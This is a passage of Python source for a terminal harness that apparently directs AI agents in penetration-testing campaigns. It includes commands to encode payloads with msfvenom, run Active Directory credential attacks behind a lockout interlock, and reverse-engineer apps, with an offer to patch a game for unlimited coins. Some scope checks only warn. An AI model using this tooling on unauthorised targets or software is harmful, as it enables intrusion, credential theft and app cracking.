        if report is not None:
            self._sys_line(f"report archived: {report}", ok=True)
            self._sys_line(f"case kept (potfile and hashes): {case}")
        else:
            self._sys_line(
                f"no report found — case kept for inspection: {case}", warn=True)

    def _cmd_obfuscate(self, args) -> None:
        """`/obfuscate` — run a payload through msfvenom encoders, or read a file.

        Three shapes, told apart by what stands in front of the command:

        `/obfuscate <file>`   analyse a payload file by extension and name the
                              encoders that fit it — no payload ids needed.
        `/obfuscate <payload> <encoder> [--iterations N] [--lhost IP] [--lport N]`
                              build it; `--dry-run` prints the exact msfvenom
                              command and builds nothing.
        `/obfuscate list`     every measured pairing, `--analyze <payload>`
                              reads one payload.

        `zimzilla.obfuscate` prints its report, so the text is captured and
        replayed into the pane rather than left on a stdout the TUI owns. The
        capture runs on a worker: `list`, `--analyze` and a real build shell
        out to msfvenom, which answers in seconds, and a tool that slow must
        not hold the UI thread while it works.
        """
        import contextlib
        import io

        from zimzilla import obfuscate as ob_mod

        argv = [str(a) for a in (args or [])]

        def _run() -> None:
            buf = io.StringIO()
            try:
                with contextlib.redirect_stdout(buf):
                    ob_mod.handle(argv)
            except Exception as exc:  # noqa: BLE001 — a command never takes the TUI down
                self.call_from_thread(
                    self._sys_line, f"/obfuscate: {exc}", warn=True)
                return
            out = buf.getvalue().rstrip()
            self.call_from_thread(
                self._sys_line, out or "  (nothing to report)")

        self.run_worker(_run, thread=True, exclusive=True,
                        group="obfuscate", name="obfuscate")

    # ---- /ad ---------------------------------------------------------------
    def _cmd_ad(self, args) -> None:
        """/ad <domain> --ack <domain> — an Active Directory campaign.

        `/bug-hunt` with a different doctrine and a safety interlock, and one
        gate in front of it. The gate is the operator typing the domain back:
        not a security control, a speed bump that makes "I am about to run
        credential attacks against *this* domain" something they had to say.
        Everything about why is in zimzilla/ad.py.

        ``--wave N``, ``--fresh`` and the rest of the flag handling are
        `/bug-hunt`'s, parsed the same way, because they mean the same thing —
        the wave model is the engine's and the doctrine does not change it.
        ``--lockout N`` is AD's alone: it is the number the interlock is built
        from, and getting it wrong is the one mistake here that costs a client
        their Monday.
        """
        p = self.palette

        # `/ad tools` — the probe on demand. Answers while busy, because "what
        # does this box actually have" is worth asking mid-campaign and starts
        # no turn. Checked before anything else so it needs no target.
        if args and args[0].lower() == "tools":
            self._cmd_ad_tools()
            return

        # --fresh/-f is a bare flag, so it is filtered rather than parsed.
        fresh = any(a in ("--fresh", "-f") for a in args)
        rest = [a for a in args if a not in ("--fresh", "-f")]

        # --arm is the opt-in to the destructive verbs. Off unless asked for,
        # and named in the banner either way so an armed run is never invisible.
        armed = any(a in ("--arm",) for a in args)
        rest = [a for a in rest if a != "--arm"]

        # The value-taking flags, parsed together: each consumes the token after
        # it, and every malformed form is refused here rather than becoming part
        # of the domain string. `--ack` is the exception — its value is the
        # domain itself, so it is captured rather than validated as a number.
        wave_number: int | None = None
        lockout = ad_mod.DEFAULT_LOCKOUT
        ack: str | None = None
        stripped: list[str] = []
        i = 0
        while i < len(rest):
            arg = rest[i]
            name = arg.partition("=")[0]
            if name in ("--wave", "--lockout", "--ack"):
                value = arg.partition("=")[2] if "=" in arg else (
                    rest[i + 1] if i + 1 < len(rest) else "")
                if "=" not in arg:
                    i += 1  # consume the value too
                if not value:
                    self._sys_line(f"{name} needs a value, e.g. "
                                   f"/ad corp.local {name} "
                                   f"{'3' if name != '--ack' else 'corp.local'}",
                                   warn=True)
                    return
                if name == "--ack":
                    ack = value
                elif not value.isdigit() or int(value) < 1:
                    if name == "--wave":
                        self._sys_line(
                            f"⚠ --wave takes a wave number of 1 or more, not "
                            f"{value!r}. Wave 0 is recon — it has no briefs to "
                            "run.", warn=True)
                    else:
                        self._sys_line(
                            f"⚠ --lockout takes a whole number of attempts, "
                            f"not {value!r} — the count after which the domain "
                            "locks an account.", warn=True)
                    return
                elif name == "--wave":
                    wave_number = int(value)
                else:
                    lockout = int(value)
            else:
                stripped.append(arg)
            i += 1
        rest = stripped

        if not rest:
            self._ad_usage()
            return

        # The domain is one token, not a sentence: `validate_target` is what
        # says so, and it is also what normalises the case and the trailing dot
        # the ack is compared against.
        try:
            domain = ad_mod.validate_target(" ".join(rest))
        except ValueError as e:
            self._sys_line(f"⚠ {e}", warn=True)
            return

        # The gate. A missing ack and a wrong ack are refused identically — the
        # message is the line to run, either way, and saying which half was
        # wrong would only help someone guessing.
        if ack is None or ack.strip().lower().rstrip(".") != domain:
            self._sys_line(
                f"⚠ /ad is gated. Confirm the domain by typing it back:", warn=True)
            self._sys_line(f"  {ad_mod.refusal(domain)}", warn=True)
            return

        if self.busy:
            self._sys_line("harness is busy — Ctrl+C to interrupt", warn=True)
            return

        # The probe runs here, once, and its result goes three places: this
        # banner, the recon prompt the agents are given, and the list of
        # vectors that are out of scope for the run. That is the "detect and
        # degrade" decision — a vector whose tooling is absent is skipped and
        # *named as skipped*, rather than sending an agent after a binary that
        # is not on the box.
        probes = ad_mod.probe_tools()

        # Warn but proceed, exactly as `/bug-hunt` does: AGENTS.md treats any
        # target the operator declares as authorised, and the deny-list still
        # hard-blocks mid-campaign.
        allowed, reason = self.agent.scope.allows(domain)
        if not allowed:
            self._sys_line(f"⚠ not in allow.yaml — {reason}", warn=True)
            self._sys_line("running anyway; out-of-scope hosts stay hard-blocked")

        try:
            directory = hunt_mod.case_dir(self.cfg, domain, ad_mod.AD_KIND)
        except ValueError as e:
            self._sys_line(f"⚠ {e}", warn=True)
            return

        reused = None if fresh else hunt_mod.find_recon(directory)

        present = [q for q in probes if q.present]
        missing = [q for q in probes if not q.present]
        skipped = ad_mod.unavailable_vectors(probes)

        t = Text()
        t.append("  ◈ DOMAIN    ", style=f"bold {p.accent}")
        t.append(f"{domain}\n", style=f"bold {p.primary}")
        t.append("  ◈ RECON     ", style=f"bold {p.accent}")
        if fresh:
            t.append("--fresh — remapping the domain\n", style=p.primary)
        elif reused is not None:
            t.append(
                f"reusing notes from {reused.path.name} "
                f"({reused.age_days}d old) — no remap\n",
                style=p.primary,
            )
        else:
            t.append("mapping the domain — DCs, functional level, surface\n",
                     style=p.primary)
        t.append("  ◈ TOOLS     ", style=f"bold {p.accent}")
        t.append(f"{len(present)}/{len(probes)} present", style=p.primary)
        if missing:
            t.append(f"  ·  absent: {', '.join(q.name for q in missing)}",
                     style=p.dim)
        t.append("\n", style=p.dim)
        if skipped:
            t.append("  ◈ DEGRADED  ", style=f"bold {p.amber}")
            t.append(
                f"{', '.join(skipped)} — no tooling on this host; those vectors "
                "are skipped and will be reported as skipped\n", style=p.dim)
        # The interlock's settings, stated before the run rather than discovered
        # by hitting them. `limit` is the number the operator can actually
        # spend, which is lockout - 1 — the distinction between "the domain
        # locks at five" and "you get four" is the whole point of the class.
        t.append("  ◈ INTERLOCK ", style=f"bold {p.accent}")
        t.append(
            f"locks at {lockout}  ·  {max(1, lockout - 1)} credential "
            f"attempt(s) permitted  ·  {ad_mod.DEFAULT_RATE:g}/s, "
            f"burst {ad_mod.DEFAULT_BURST}\n", style=p.primary)
        t.append("  ◈ WRITES    ", style=f"bold {p.accent}")
        if armed:
            t.append("ARMED — destructive commands are permitted this run\n",
                     style=f"bold {p.amber}")
        else:
            t.append(
                "read-only — ACL changes, password resets and relay writes are "
                "refused (--arm to permit)\n", style=p.primary)
        running = wave_number or hunt_mod.next_wave_number(directory)
        t.append("  ◈ WAVE      ", style=f"bold {p.accent}")
        t.append(f"wave {running} — ", style=f"bold {p.primary}")
        t.append(
            f"{hunt_mod.HUNT_WAVE_SIZE} agents, all concurrent, then it stops\n"
            if wave_number is None else
            f"{hunt_mod.HUNT_WAVE_SIZE} agents, all concurrent\n",
            style=p.primary,
        )
        t.append("  ◈ EVIDENCE  ", style=f"bold {p.accent}")
        t.append(str(directory) + "\n", style=p.dim)
        t.append("  ◈ NOTICE    ", style=f"bold {p.amber}")
        t.append(
            "authorised use only — a domain you own, a consented audit, or a "
            "declared engagement with a known lockout policy\n",
            style=p.dim,
        )
        t.append("  · ", style=p.dim)
        t.append("/stop-hunt", style=p.primary)
        t.append(" ends the wave   ·   ", style=p.dim)
        t.append("/summary-hunt", style=p.primary)
        t.append(" writes the report   ·   ", style=p.dim)
        t.append("/findings", style=p.primary)
        t.append(" shows the tracker   ·   ", style=p.dim)
        t.append("/ad tools", style=p.primary)
        t.append(" re-probes the tooling\n", style=p.dim)
        self._chat_pane().write_block(t)

        pane = self._zim_pane()
        if pane is not None:
            pane.show_hunt(domain, hunt_mod.HUNT_WAVE_SIZE)

        self._run_ad(domain, probes=probes, fresh=fresh,
                     wave_number=wave_number, lockout=lockout, armed=armed)

    # ---- /reverse-engineer -------------------------------------------------

    def _cmd_reverse_engineer(self, args) -> None:
        """`/reverse-engineer <path>` — map an artifact, then ask what to change.

        Read-only up to the last step. The map is built here, on this machine,
        from the file's own bytes: no model, no network, and the artifact is
        neither executed nor modified. What the agent receives is that map — so
        the turn that follows starts from evidence rather than from a guess
        about what the file probably is.

        The turn's job is to work out what the artifact *is* and then ask the
        operator what they want from it. It is deliberately not asked to make
        the change: the preference is the point, and an agent that patches a
        binary before asking has produced exactly what was not wanted. The
        option menu is product-specific on purpose — a Flappy Bird clone is
        offered unlimited coins and no ad breaks, and nothing in this file
        knows what Flappy Bird is.

        `--map` stops before the turn entirely. The map alone is often the
        whole answer, and it is the version that is safe to run against a file
        whose provenance you are unsure of — nothing leaves the process.
        """
        p = self.palette
        map_only = any(a in ("--map", "-m") for a in args)
        rest = [a for a in args if a not in ("--map", "-m")]

        if not rest:
            self._reverse_usage()
            return

        # Quoted paths are stripped so `/reverse-engineer "My App.apk"` means
        # what it reads as; a path with spaces has to be quoted to survive the
        # command splitter, and leaving the quotes on would look for a file
        # whose name starts with a quote mark.
        raw = " ".join(rest)
        if len(raw) >= 2 and raw[0] == raw[-1] and raw[0] in "\"'":
            raw = raw[1:-1]

        # Resolved against the session workdir, through the jail, like every
        # other path this harness is handed. A bare `app.apk` has to mean
        # `<workdir>/app.apk` — resolving it against the process cwd would make
        # the same command mean a different file depending on where `zimzilla`
        # happened to be launched from, which is the bug the jail exists for.
        from ..sandbox import SandboxError, resolve_in_jail
        try:
            path = resolve_in_jail(self.cfg.workdir, raw, self.cfg.unsafe,
                                   must_exist=True)
        except SandboxError as exc:
            self._sys_line(f"refused: {exc}", warn=True)
            return

        # `/reverse-engineer` is in BUSY_OK so `--map` stays typeable mid-turn;
        # the full run would interleave a second turn into the live one.
        if self.busy and not map_only:
            self._sys_line("harness is busy — Ctrl+C to interrupt", warn=True)
            return

        # `identify` and `inventory` are documented never to raise: an
        # unreadable artifact is described, not thrown. No handler here,
        # because one would only hide the day that stops being true.
        artifact = reverse_mod.identify(path)

        inv = reverse_mod.inventory(artifact)
        probes = reverse_mod.probe_tools()
        self._chat_pane().write_block(
            self._render_artifact_map(artifact, inv, probes))

        if map_only:
            self._sys_line(
                "--map — nothing was sent to the model, nothing was written",
                ok=True)
            return

        self._run_turn(
            reverse_mod.build_prompt(artifact, inv, probes),
            display=f"⌬ /reverse-engineer {path.name}",
        )

    def _render_artifact_map(self, art, inv, probes) -> Text:
        """The map, for the transcript. Rendering only — no probing here."""
        p = self.palette
        t = Text()
        t.append("  ARTIFACT   ", style=f"bold {p.accent}")
        t.append(f"{art.path.name}\n", style=f"bold {p.primary}")
        t.append("  KIND       ", style=f"bold {p.accent}")
        t.append(f"{art.label}", style=p.primary)
        t.append(f"  ({art.kind})\n", style=p.dim)
        t.append("  SIZE       ", style=f"bold {p.accent}")
        t.append(reverse_mod.human_size(art.size) + "\n", style=p.dim)
        if art.sha256:
            t.append("  SHA256     ", style=f"bold {p.accent}")
            t.append(art.sha256[:32] + "…\n", style=p.dim)
        if art.magic:
            t.append("  HEADER     ", style=f"bold {p.accent}")
            t.append(art.magic + "\n", style=p.dim)

        if inv.facts:
            t.append("\n  FACTS\n", style=f"bold {p.accent}")
            for k, v in inv.facts:
                t.append(f"  {k:<16}", style=p.primary)
                t.append(f"{v}\n", style=p.dim)

        if inv.members:
            t.append(f"\n  {reverse_mod.member_heading(art.kind)}\n",
                     style=f"bold {p.accent}")
            for name, size in inv.members:
                t.append(f"  {reverse_mod.human_size(size):>10}  ",
                         style=p.dim)
                t.append(f"{name}\n", style=p.primary)

        if inv.signals:
            t.append("\n  STRINGS WORTH NOTING\n", style=f"bold {p.accent}")
            for category, value in inv.signals:
                t.append(f"  {category:<10}", style=p.amber)
                t.append(f"{value}\n", style=p.dim)

        if inv.notes:
            t.append("\n  NOTES\n", style=f"bold {p.accent}")
            for note in inv.notes:
                t.append("  · ", style=p.accent)
                t.append(f"{note}\n", style=p.dim)

        covered, total, missing = self._reverse_coverage(art.kind, probes)
        t.append("\n  TOOLING    ", style=f"bold {p.accent}")
        t.append(f"{covered}/{total} capabilities covered by this host\n",
                 style=p.primary)
        if missing:
            t.append("  MISSING    ", style=f"bold {p.amber}")
            t.append(", ".join(reverse_mod.CAPABILITY_LABELS.get(c, c)
                               for c in missing) + "\n", style=p.dim)
            t.append("  ", style=p.dim)
            t.append(f"/reverse-engineer-tools {art.kind}",
                     style=f"bold {p.primary}")
            t.append("  for what to install\n", style=p.dim)
        return t

    def _reverse_coverage(self, kind, probes):
        """(covered, total, missing capabilities) for one artifact kind."""
        status = reverse_mod.capability_status(kind, probes)
        have = [c for c, h, _ in status if h]
        miss = [c for c, h, _ in status if not h]
        return len(have), len(status), miss

    def _reverse_usage(self) -> None:
        p = self.palette
        t = Text()
        t.append("  REVERSE ENGINEER\n\n", style=f"bold {p.accent}")
        for command, blurb in reverse_mod.USAGE_LINES:
            t.append(f"  {command:<34}", style=f"bold {p.primary}")
            t.append(blurb + "\n", style=p.dim)
        t.append("\n  Works on ", style=p.dim)
        t.append(".apk · .jar · .zip · .exe · .dll · .so · ELF · Mach-O · "
                 ".dex · .sh and other scripts", style=p.primary)
        t.append("\n  — and on a directory, which it triages first.\n", style=p.dim)
        # Say this here rather than only in the refusal: a path outside the
        # session directory is the single most likely way this command gets
        # used wrongly, and the message it gets back should not be the first
        # time the operator learns there is a boundary.
        t.append(f"\n  Paths resolve against the session directory "
                 f"({self.cfg.workdir}).\n", style=p.dim)
        t.append("\n  The map is built locally from the file's own bytes. "
                 "Nothing is\n  executed, nothing is modified, and with "
                 "--map nothing is sent anywhere.\n", style=p.dim)
        t.append("\n  Point it at artifacts you own or are authorised to take "
                 "apart.\n", style=p.amber)
        self._chat_pane().write_block(t)

    def _cmd_reverse_engineer_tools(self, args) -> None:
        """`/reverse-engineer-tools [kind]` — what this host has, and what it lacks.

        The whole catalogue, or one artifact type's slice of it. Grouped by
        capability rather than by program because the question is "can I do
        this work here", and three decompilers with none of them installed is
        a gap while one working disassembler out of four is not.

        Answers while the harness is busy: it is a `shutil.which` sweep that
        starts no turn, and "what does this box have" is worth asking mid-run.
        """
        p = self.palette
        probes = reverse_mod.probe_tools()
        present = [q for q in probes if q.present]
        absent = [q for q in probes if not q.present]

        kind = ""
        if args:
            kind = args[0].lower()
            if kind not in reverse_mod.KIND_ORDER:
                self._sys_line(
                    f"unknown artifact kind: {kind} — try "
                    + " | ".join(reverse_mod.KIND_ORDER), warn=True)
                return

        t = Text()
        t.append("  REVERSE ENGINEERING TOOLING", style=f"bold {p.accent}")
        if kind:
            t.append(f"  · {reverse_mod.KIND_LABELS[kind]}",
                     style=f"bold {p.primary}")
        t.append("\n\n")
        t.append(f"  {len(present)}/{len(probes)} present\n", style=p.primary)

        # The slice for this artifact type, if one was named. `rel` is the set
        # of names it covers, so ABSENT can be filtered by the same slice
        # rather than re-running `tools_for`.
        relevant = reverse_mod.tools_for(kind, probes) if kind else None
        shown_present = [q for q in (relevant if relevant is not None else present)
                         if q.present]
        rel = {q.name for q in relevant} if relevant is not None else None

        t.append("\n  PRESENT\n", style=f"bold {p.accent}")
        if shown_present:
            for q in shown_present:
                t.append(f"  ✔ {q.name:<22}", style=p.primary)
                t.append(f"{reverse_mod.CAPABILITY_LABELS.get(q.capability, q.capability)}\n",
                         style=p.dim)
        else:
            t.append("  (none relevant to this artifact type)\n", style=p.dim)

        shown_absent = [q for q in absent if rel is None or q.name in rel]
        if shown_absent:
            t.append("\n  ABSENT\n", style=f"bold {p.accent}")
            for q in shown_absent:
                t.append(f"  ✘ {q.name:<22}", style=p.amber)
                t.append(f"{q.hint}\n", style=p.dim)

        # Coverage per artifact type: the one number that says whether an
        # artifact can actually be worked on here, rather than whether one
        # particular program happens to be installed.
        kinds = [kind] if kind else [k for k in reverse_mod.KIND_ORDER
                                     if k != "dir"]
        t.append("\n  COVERAGE BY TYPE\n", style=f"bold {p.accent}")
        for k in kinds:
            covered, total, missing = self._reverse_coverage(k, probes)
            label = reverse_mod.KIND_LABELS.get(k, k)
            style = p.primary if missing else p.dim
            t.append(f"  {label:<20}", style=style)
            t.append(f"{covered}/{total}  ", style=p.dim)
            t.append(("missing: " + ", ".join(
                reverse_mod.CAPABILITY_LABELS.get(c, c) for c in missing)
                + "\n") if missing else "complete\n", style=p.dim)

        gaps = reverse_mod.missing_tools(probes)
        t.append("\n  TO INSTALL\n", style=f"bold {p.accent}")
        t.append("  Package names where a distro package exists, upstream "
                 "project names\n  where the tool only ships as a release "
                 "(jadx, Ghidra, apktool):\n", style=p.dim)
        line = "  "
        for hint, _name in gaps:
            if len(line) + len(hint) > 74:
                t.append(line.rstrip() + "\n", style=p.primary)
                line = "  "
            line += hint + "  "
        if line.strip():
            t.append(line.rstrip() + "\n", style=p.primary)
        self._chat_pane().write_block(t)

    def _cmd_ad_tools(self) -> None:
        """`/ad tools` — what the AD toolchain looks like on this host.

        The same probe the campaign runs, on demand: an operator about to plan
        around certipy wants to know whether certipy is here *before* the run,
        and one who has just installed it wants to confirm the campaign will
        now see it.
        """
        p = self.palette
        probes = ad_mod.probe_tools()
        present = [q for q in probes if q.present]
        missing = [q for q in probes if not q.present]
        skipped = ad_mod.unavailable_vectors(probes)

        t = Text()
        t.append("  AD TOOLING\n\n", style=f"bold {p.accent}")
        t.append(f"  {len(present)}/{len(probes)} present\n\n", style=p.primary)
        t.append("  PRESENT\n", style=f"bold {p.accent}")
        for q in present:
            t.append(f"  ✔ {q.name:<22}", style=p.primary)
            t.append(f"{q.vector}\n", style=p.dim)
        if not present:
            t.append("  (none)\n", style=p.dim)
        if missing:
            t.append("\n  ABSENT\n", style=f"bold {p.accent}")
            for q in missing:
                t.append(f"  ✘ {q.name:<22}", style=p.amber)
                t.append(f"{q.hint}\n", style=p.dim)
        t.append("\n  ", style=p.dim)
        if skipped:
            t.append("SKIPPED VECTORS  ", style=f"bold {p.amber}")
            t.append(
                f"{', '.join(skipped)} — every tool for these is absent, so a "
                "campaign would report them as skipped rather than run them\n",
                style=p.dim)
        else:
            t.append("SKIPPED VECTORS  ", style=f"bold {p.accent}")
            t.append("none — every vector has at least one tool\n", style=p.dim)
        self._chat_pane().write_block(t)

    def _ad_usage(self) -> None:
        p = self.palette
        t = Text()
        t.append("  ACTIVE DIRECTORY\n\n", style=f"bold {p.accent}")
        t.append("  /ad <domain> --ack <domain>  ", style=f"bold {p.primary}")
        t.append("recon, then one wave of AD vectors, then stop\n", style=p.dim)
        t.append("  /ad <domain> --ack <domain> --wave N  ", style=f"bold {p.primary}")
        t.append("run wave N specifically\n", style=p.dim)
        t.append("  /ad <domain> --ack <domain> --lockout N  ",
                 style=f"bold {p.primary}")
        t.append("how many bad passwords lock an account (default 5)\n", style=p.dim)
        t.append("  /ad <domain> --ack <domain> --fresh  ", style=f"bold {p.primary}")
        t.append("remap even if recon is already on disk\n", style=p.dim)
        t.append("  /ad <domain> --ack <domain> --arm  ", style=f"bold {p.primary}")
        t.append("permit destructive commands (off by default)\n", style=p.dim)
        t.append("  /ad tools            ", style=f"bold {p.primary}")
        t.append("what AD tooling this host actually has\n", style=p.dim)
        t.append("\n  The gate is the domain typed back. It is not a security\n",
                 style=p.dim)
        t.append("  control — it makes the target something you had to say.\n\n",
                 style=p.dim)
        t.append("  The interlock is arithmetic, not a promise: one shared\n",
                 style=p.dim)
        t.append("  throttle, a hard attempt counter, and a breaker that trips\n",
                 style=p.dim)
        t.append("  at ", style=p.dim)
        t.append("lockout - 1", style=p.primary)
        t.append(" and refuses every credential-bearing\n", style=p.dim)
        t.append("  command after it. Writes to the directory are refused\n",
                 style=p.dim)
        t.append("  outright unless you pass ", style=p.dim)
        t.append("--arm", style=p.primary)
        t.append(".\n\n", style=p.dim)
        t.append("  Wave 1 is the unauthenticated surface — null sessions,\n",
                 style=p.dim)
        t.append("  AS-REP roasting, anonymous LDAP, SMB signing, ADCS\n",
                 style=p.dim)
        t.append("  reachability. Later waves are planned against what it got.\n",
                 style=p.dim)
        t.append("  Evidence lands in ", style=p.dim)
        t.append(f"{Path(self.cfg.state_dir) / 'hunts'}/ad-<domain>/\n",
                 style=p.primary)
        t.append("  Run it under ", style=p.dim)
        t.append("/mode zim", style=p.primary)
        t.append(" so the agents follow your AGENTS.md doctrine.\n", style=p.dim)
        self._chat_pane().write_block(t)

    def on_wave_overlay_stop_requested(
            self, event: WaveOverlay.StopRequested) -> None:
        """``ctrl+x`` in the wave view — the same thing ``/stop-hunt`` does.

        Routed through ``_cmd_stop_hunt`` rather than setting the flag here, so
        the two ways to stop a campaign cannot drift apart. The view has already
        confirmed the keypress in its own footer, which matters because the line
        ``_cmd_stop_hunt`` writes goes to the transcript behind the overlay.
        """
        self._cmd_stop_hunt(None)

    def _cmd_stop_hunt(self, args) -> None:
        """/stop-hunt — end the campaign in this session. Works while busy.

        This session's campaign, not every campaign: with two engagements
        running, "stop" means the one the operator is looking at. The other
        session's wave is a separate run they did not ask to end.
        """
        run = self._hunt_run
        if run is None:
            others = [s for s in self.book
                      if s.hunt_run is not None and s.uid != self._sess.uid]
            if others:
                names = ", ".join(s.label for s in others)
                self._sys_line(
                    f"no hunt is running here — {names} has one "
                    f"(/sessions to switch)", warn=True)
            else:
                self._sys_line("no hunt is running", warn=True)
            return
        self._hunt_stop.set()
        self._sys_line("stop requested — cancelling the wave…", warn=True)

    def _cmd_summary_hunt(self, args) -> None:
        """/summary-hunt — the closing report.

        Mid-hunt this only *queues* the summary: it runs at the next wave
        boundary, because a second turn streaming into the same transcript
        would corrupt the one already running. With no hunt live, it writes the
        report straight from the archived findings of the most recent campaign.
        """
        if self._hunt_run is not None:
            self._hunt_summary_queued = True
            self._sys_line(
                f"summary queued — it runs at the end of wave "
                f"{self._hunt_run.wave}", ok=True,
            )
            return

        latest = self._latest_hunt_dir()
        if latest is None:
            self._sys_line("no hunt has run in this session yet", warn=True)
            return
        run = hunt_mod.load_run(latest)
        if run is None:
            self._sys_line(f"no findings archived in {latest}", warn=True)
            return
        self._run_summary(run)

    def _cmd_findings(self, args) -> None:
        """/findings — the tracker, as its own window.

        Mid-hunt it opens the live campaign's findings; with no hunt running it
        reads the most recent campaign off disk, the same way `/summary-hunt`
        does, so the tracker is still answerable after the campaign has ended.
        Opening it again closes it, so the command toggles.
        """
        panel = self._findings_panel
        if panel is not None:
            self._close_findings()
            return

        if self._hunt_run is not None:
            run = self._hunt_run
            target, live = run.target, True
        else:
            latest = self._latest_hunt_dir()
            run = hunt_mod.load_run(latest) if latest is not None else None
            if run is None:
                self._sys_line(
                    "no findings yet — run /bug-hunt, or /findings after one "
                    "has finished", warn=True)
                return
            target, live = run.target, False

        # The panel reads finding *dicts*, the same shape the hunt events carry,
        # so one renderer serves both the panel and the transcript line.
        findings = [hunt_mod._finding_dict(f) for f in run.ranked()]
        screen = FindingsPanel(self.palette, target=target, live=live)
        screen.set_findings(findings)
        self._findings_panel = screen
        # The callback captures the session that opened the panel. A modal is
        # app-global, so the operator can switch sessions while it is up — and
        # the close must clear the slot on the session that owns it, not on
        # whichever one happens to be active when the screen is dismissed.
        owner = self._sess
        try:
            self.push_screen(screen, lambda _r=None: self._findings_closed(owner))
        except Exception:
            self._findings_panel = None

    def _findings_closed(self, owner=None) -> None:
        session = owner or self._sess
        session.findings_panel = None

    def _cmd_report_bug_hunt(self, args) -> None:
        """/report-bug-hunt — the evidence-only report, every wave.

        No model call: the report is assembled from what was recorded, so
        nothing in it is a paraphrase of evidence. That is the difference from
        `/summary-hunt`, which is a written narrative with remediation and is
        the right document for a different reader.

        Refused while the harness is busy, because the live run's findings are
        still arriving and a report built from half a wave is a report that
        under-counts. The archived campaign is read instead — the same path
        `/summary-hunt` uses with no hunt live.
        """
        if self.busy:
            self._sys_line(
                "harness is busy — /stop-hunt the wave first, then write the "
                "report", warn=True)
            return

        latest = self._latest_hunt_dir()
        if latest is None:
            self._sys_line("no hunt has run in this session yet", warn=True)
            return
        run = hunt_mod.load_run(latest)
        if run is None or not run.findings:
            self._sys_line(f"no findings archived in {latest}", warn=True)
            return

        try:
            path = hunt_mod.write_evidence_report(self.cfg, run)
        except OSError as e:
            self._sys_line(f"⚠ could not write the report — {e}", warn=True)
            return
        if path is None:
            self._sys_line("nothing to report", warn=True)
            return

        p = self.palette
        t = Text()
        t.append("  ◈ REPORT    ", style=f"bold {p.accent}")
        t.append(f"{len(run.findings)} finding(s), "
                 f"{len(run.wave_records) or run.wave} wave(s)\n",
                 style=f"bold {p.primary}")
        t.append("  ◈ EVIDENCE  ", style=f"bold {p.accent}")
        t.append(str(path) + "\n", style=p.dim)
        self._chat_pane().write_block(t)
        self._sys_line("evidence only — no remediation, no narrative; "
                       "/summary-hunt writes the other report", ok=True)

    def _refresh_findings(self) -> None:
        """Repaint the open tracker from the live run, if there is one.

        Reads the run rather than the event so the panel and the transcript
        cannot disagree about what was found, and a duplicate the tracker
        dropped stays dropped.
        """
        panel = self._findings_panel
        run = self._hunt_run
        if panel is None or run is None:
            return
        try:
            panel.set_findings([hunt_mod._finding_dict(f) for f in run.ranked()])
        except Exception:
            pass

    def _close_findings(self) -> None:
        panel = self._findings_panel
        self._findings_panel = None
        if panel is not None:
            try:
                panel.dismiss(None)
            except Exception:
                pass

    def _latest_hunt_dir(self) -> Path | None:
        """The campaign `/summary-hunt` and `/findings` should read.

        This session's own campaign wins, and that is the fix for a real
        misfire: the operator runs a wave, asks for the report one line later,
        and the report is written about a *different* target. The heuristic
        below is a guess, and on a machine holding more than one campaign the
        guess is wrong often enough to matter — most sharply for the campaign
        left by the old unbounded loop, whose files boot re-filing rewrites with
        a fresh mtime. Nothing about that campaign is recent; only its metadata
        is. So the run this session started, which is not a guess at all, is
        preferred whenever there is one.
        """
        if self._hunt_dir is not None and self._hunt_dir.is_dir():
            return self._hunt_dir

        # Otherwise the most recently written campaign. `_campaign_dirs` orders
        # by the newest *artefact* rather than the directory's own mtime, for
        # the reason documented there: writing a file into a directory does not
        # touch the directory, but `migrate_hunts` moving files into one bumps
        # it to now — so the directory's mtime can rank a campaign that ran last
        # week above one that finished an hour ago. It is the same trap in both
        # places, and it already has a correct answer in `tools.py`.
        try:
            dirs = tools_mod._campaign_dirs(self.cfg.state_dir)
        except Exception:  # noqa: BLE001
            return None
        return dirs[0] if dirs else None

    @session_work(exclusive=True)
    async def _run_summary(self, run) -> None:
        """Write a closing report for a finished campaign, off the UI thread.

        The body is the model's prose, but the report is *always* written: a
        turn that returns nothing still gets the deterministic evidence report
        as its body, and the operator is told which of the two they are looking
        at. This used to archive a frontmatter-only file under a cheerful
        "report archived" — 80 bytes, no findings, and no way to tell a model
        that produced nothing from a campaign that found nothing.
        """
        p = self.palette
        chat = self._chat_pane()
        bar = self._status_bar()
        if chat is None or bar is None:
            return
        self.busy = True
        bar.set_activity("writing the hunt report", busy=True)
        chat.write_block(R.turn_marker(self.agent.turn_count + 1, p))
        chat.write_block(R.user_prompt_block("⚑ /summary-hunt", p))
        try:
            text = ""
            async for ev in self.agent.run_turn(hunt_mod.summary_prompt(run)):
                if ev.get("type") == "text_delta":
                    text += ev.get("text", "")
                await self._handle_event(ev)
            # No prose means the narrative half failed — an upstream that
            # answered with a tool call, a turn that hit an error, a model that
            # returned nothing. The findings are already on disk, so the report
            # falls back to what was recorded rather than to an empty file, and
            # says so, so nobody reads a machine-written report as the model's
            # assessment.
            narrated = bool(text.strip())
            if not narrated:
                text = hunt_mod.build_evidence_report(run)
            path = hunt_mod.write_summary(self.cfg, run, text)
            if narrated:
                self._sys_line(f"report archived: {path}", ok=True)
            else:
                self._sys_line(
                    f"the model returned no report — archived the recorded "
                    f"evidence instead: {path}", warn=True)
        except Exception as e:  # noqa: BLE001
            chat.write_block(R.error_block(
                f"summary failed: {type(e).__name__}: {e}", p))
        finally:
            self.busy = False
            bar.set_activity("idle", busy=False)
            bar.render_bar()
            self._sync_rails()
            self.query_one("#input", Input).focus()

    @session_work(exclusive=True)
    async def _run_hunt(self, target: str, *, fresh: bool = False,
                        wave_number: int | None = None,
                        loop: bool = False,
                        kind: "hunt_mod.CampaignKind | None" = None,
                        on_finish=None) -> None:
        """The campaign worker: recon, then wave(s).

        Shaped like _run_team — busy flag, an on_event sink, a spinner, and a
        finally that restores idle state — but the loop inside lives in
        zimzilla/hunt.py so it can be tested without a terminal.

        ``fresh`` is forwarded to ``run_hunt``: it forces the mapping phase even
        when the scope already has recon on disk. ``wave_number`` names the wave
        to run; None means the next one the scope has not run yet. ``loop``
        keeps planning wave after wave until ``/stop-hunt``. See
        ``_cmd_bug_hunt``.

        ``kind`` selects the doctrine; None is ``HUNT_KIND``, `/bug-hunt`
        exactly as it shipped. ``/ad`` is a *call* into this same worker rather
        than a copy of it, because the recon overlay, the wave web, the tracker
        rail, the stop flag and the closing report are the engine's and none of
        them are doctrine-specific. What it adds is one sink of its own, over
        the same event stream — see ``_run_ad``.

        ``on_finish`` is called once the campaign is over, from inside this
        worker's own ``finally``. It is how `/ad` reports what the interlock
        did: this method is ``@work``-decorated, so it returns a Worker and
